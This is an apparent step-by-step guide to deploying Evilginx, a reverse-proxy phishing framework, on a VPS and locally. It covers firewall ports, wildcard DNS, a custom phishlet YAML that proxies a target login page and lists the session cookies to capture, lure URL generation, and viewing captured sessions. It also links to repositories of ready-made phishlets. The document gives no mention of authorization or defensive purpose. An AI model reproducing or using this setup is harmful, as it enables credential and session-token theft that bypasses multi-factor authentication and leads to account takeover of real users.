# 🔥 Evilginx Setup Guide — VPS + Local

> Complete walkthrough: firewall, config, DNS, custom phishlet, lures, sessions.

---

## 🧱 STEP 1: VPS & Local Ports + Firewall

Evilginx needs **80 (HTTP)** and **443 (HTTPS)** open. **22 (SSH)** is already open. **53 (UDP)** may be needed if Evilginx does DNS resolution itself.

### ☁️ VPS — Cloud Security Group / Ingress Rules

| Protocol | Port | Description |
| :--- | :--- | :--- |
| TCP | 80 | HTTP traffic (SSL cert generation) |
| TCP | 443 | HTTPS reverse proxy traffic |
| TCP | 22 | SSH (for you) |
| UDP | 53 | DNS resolution (some setups) |

### 🖥️ VPS — OS Firewall (UFW)

Run on the VPS via SSH:

```bash
sudo ufw allow 22/tcp
sudo ufw allow 80/tcp
sudo ufw allow 443/tcp
sudo ufw allow 53/udp
sudo ufw enable
sudo ufw status
```

### 💻 Local Machine

Evilginx in developer mode binds to `127.0.0.1` — usually no firewall issue. If testing from another device on your LAN, allow ports 80/443.

- **Windows**: `Windows Defender Firewall` → `Advanced Settings` → `Inbound Rules` → `New Rule` → Port → TCP 80, 443 → Allow.
- **Linux**: `sudo ufw allow 80/tcp && sudo ufw allow 443/tcp`

---

## ⚙️ STEP 2: Start Evilginx & Basic Config

### 🚀 On VPS

```bash
sudo evilginx -p /usr/local/share/evilginx/phishlets/
```

Inside the Evilginx console:

```bash
config domain yourdomain.com
config ipv4 external YOUR_VPS_IP
config ipv4 bind YOUR_VPS_IP
config unauth_url https://www.google.com
```

### 🧪 Local (Developer Mode)

```bash
./evilginx2 -developer -debug
```

Console:

```bash
config domain local.test
config ipv4 external 127.0.0.1
config ipv4 bind 127.0.0.1
```

---

## 🌐 STEP 3: DNS Records (VPS)

Add these A records at your domain registrar:

| Type | Name | Value |
| :--- | :--- | :--- |
| A | `@` | `YOUR_VPS_IP` |
| A | `*` | `YOUR_VPS_IP` |
| A | `www` | `YOUR_VPS_IP` |

Verify propagation:

```bash
dig yourdomain.com +short
```

---

## 🎣 STEP 4: Build a Custom Phishlet

Phishlets are **YAML** files stored in the `phishlets` directory.

### 📝 Create the file

```bash
cd /usr/local/share/evilginx/phishlets/
sudo nano mytarget.yaml
```

### 🧬 Minimal Phishlet Structure

```yaml
name: 'MyTarget'
author: 'YourName'
min_ver: '3.0.0'

proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: 'target.com', session: true, is_landing: true}

sub_filters:
  - {triggers_on: 'target.com', orig_sub: 'login', domain: 'target.com', search: 'login.target.com', replace: 'login.yourdomain.com', mimes: ['text/html', 'application/javascript']}

auth_tokens:
  - domain: '.target.com'
    keys: ['session_cookie_name']

auth_urls:
  - url_regex: '/dashboard'
    session: true

landing_path:
  - /login
```
### use can also use 
```
https://github.com/An0nUD4Y/Evilginx-Phishlets
https://github.com/jeanlucndato/Evilginx2-Phishlets
```

### 📖 Field Reference

| Field | Meaning |
| :--- | :--- |
| `name` | Phishlet name (shown in console) |
| `author` | Your name |
| `min_ver` | Minimum Evilginx version |
| `proxy_hosts` | Subdomains to proxy |
| `phish_sub` | Your phishing subdomain (e.g. `login`) |
| `orig_sub` | Real site subdomain |
| `domain` | Real site domain (e.g. `target.com`) |
| `is_landing` | Is this the landing page (only one `true`) |
| `sub_filters` | URL rewrite rules for responses |
| `auth_tokens` | Cookies to capture |
| `auth_urls` | Post-login URL patterns |
| `landing_path` | Landing page path |

Save: `Ctrl+O` → `Enter` → `Ctrl+X`.

### 📦 Load in Evilginx

```bash
phishlets
```

If the new phishlet appears in the list, it's valid.

---

## 🎯 STEP 5: Setup & Enable Phishlet

```bash
# Set hostname
phishlets hostname mytarget login.yourdomain.com

# Enable (auto SSL cert on VPS)
phishlets enable mytarget
```

### 🧪 Local Mode

No SSL needed in `-developer` mode. After enabling, dump hosts entries:

```bash
phishlets get-hosts mytarget
```

Paste output into your **local machine** hosts file:

- **Linux**: `/etc/hosts`
- **Windows**: `C:\Windows\System32\drivers\etc\hosts`

Example:

```
127.0.0.1 login.local.test
```

---

## 🔗 STEP 6: Create Lure & Get Access URL

```bash
lures create mytarget
lures
lures get-url 0
```

You'll get something like: `https://login.yourdomain.com/AbC123XyZ`

---

## 👁️ STEP 7: View Captured Sessions

```bash
sessions
sessions 0
```

---

## 📋 Quick Reference — Full Flow

```bash
# ===== VPS =====
sudo ufw allow 80/tcp && sudo ufw allow 443/tcp && sudo ufw allow 53/udp
sudo evilginx -p /usr/local/share/evilginx/phishlets/

# Console:
config domain yourdomain.com
config ipv4 external YOUR_VPS_IP
config ipv4 bind YOUR_VPS_IP
config unauth_url https://www.google.com

# DNS: A @, A *, A www → YOUR_VPS_IP

# Create phishlet:
cd /usr/local/share/evilginx/phishlets/
sudo nano mytarget.yaml

# Setup:
phishlets hostname mytarget login.yourdomain.com
phishlets enable mytarget
lures create mytarget
lures get-url 0
sessions

# ===== Local =====
./evilginx2 -developer -debug
config domain local.test
config ipv4 external 127.0.0.1
config ipv4 bind 127.0.0.1
phishlets hostname mytarget login.local.test
phishlets enable mytarget
phishlets get-hosts mytarget   # paste into /etc/hosts
lures create mytarget
lures get-url 0
```

---

## ⚠️ Common Errors & Fixes

| Error | Fix |
| :--- | :--- |
| `SSL certificate failed` | Wait for DNS propagation, then `phishlets disable` → `enable` |
| `Domain not resolving` | Check DNS A records, verify with `dig` |
| `phishlet not found` | Filename and `name` field must match |
| `YAML syntax error` | Fix indentation (2 spaces, no tabs) |
| Local page not loading | Check hosts file, clear browser cookies |
